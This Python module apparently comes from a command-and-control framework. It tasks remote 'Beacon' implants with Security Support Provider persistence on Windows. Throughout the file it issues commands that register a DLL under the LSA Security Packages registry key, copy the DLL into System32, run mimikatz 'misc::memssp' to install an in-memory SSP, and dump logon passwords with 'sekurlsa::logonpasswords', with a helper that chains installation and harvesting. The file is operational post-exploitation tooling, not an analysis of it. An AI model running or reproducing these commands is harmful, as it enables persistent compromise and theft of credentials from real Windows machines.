"""
SSP Persistence — Security Support Provider persistence
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class SSPPersistence:
    """
    SSP persistence module
    
    Methods:
    - Install SSP via registry
    - Install SSP via Mimikatz
    - Credential harvesting via SSP
    - Remove SSP
    """
    
    @staticmethod
    def install_registry(implant_id: str, dll_path: str, name: str = "") -> Optional[int]:
        """
        Install SSP via registry
        
        Args:
            implant_id: Beacon ID
            dll_path: DLL path
            name: SSP name (optional)
            
        Returns:
            Task ID or None
        """
        # Get existing SSPs
        tasks = []
        tasks.append(manager.add_task(
            implant_id,
            f'reg query "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v "Security Packages"'
        ))
        
        # Add new SSP
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v "Security Packages" /t REG_MULTI_SZ /d "{dll_path}" /f'
        ))
        
        # Copy DLL to system directory
        tasks.append(manager.add_task(
            implant_id,
            f'copy "{dll_path}" "C:\\Windows\\System32\\{os.path.basename(dll_path)}"'
        ))
        
        return tasks[1] if len(tasks) > 1 else None
    
    @staticmethod
    def install_mimikatz(implant_id: str, dll_path: str = "mimilib.dll") -> Optional[int]:
        """
        Install Mimilib SSP via Mimikatz
        
        Args:
            implant_id: Beacon ID
            dll_path: DLL path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'mimikatz.exe "misc::memssp" exit'
        )
    
    @staticmethod
    def install_mimikatz_registry(implant_id: str, dll_path: str = "C:\\Windows\\System32\\mimilib.dll") -> Optional[int]:
        """
        Install Mimilib SSP via registry
        
        Args:
            implant_id: Beacon ID
            dll_path: DLL path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v "Security Packages" /t REG_MULTI_SZ /d "{dll_path}" /f'
        )
    
    @staticmethod
    def remove(implant_id: str, dll_name: str = "mimilib.dll") -> Optional[int]:
        """
        Remove SSP
        
        Args:
            implant_id: Beacon ID
            dll_name: DLL name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg delete "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v "Security Packages" /f'
        )
    
    @staticmethod
    def list(implant_id: str) -> Optional[int]:
        """
        List installed SSPs
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'reg query "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v "Security Packages"'
        )
    
    @staticmethod
    def harvest_credentials(implant_id: str) -> Optional[int]:
        """
        Harvest credentials using SSP
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'mimikatz.exe "sekurlsa::logonpasswords" exit'
        )
    
    @staticmethod
    def install_and_harvest(implant_id: str, dll_path: str = "mimilib.dll") -> Dict[str, Optional[int]]:
        """
        Install SSP and harvest credentials
        
        Args:
            implant_id: Beacon ID
            dll_path: DLL path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["install"] = SSPPersistence.install_mimikatz_registry(implant_id, dll_path)
        time.sleep(2)
        results["harvest"] = SSPPersistence.harvest_credentials(implant_id)
        return results
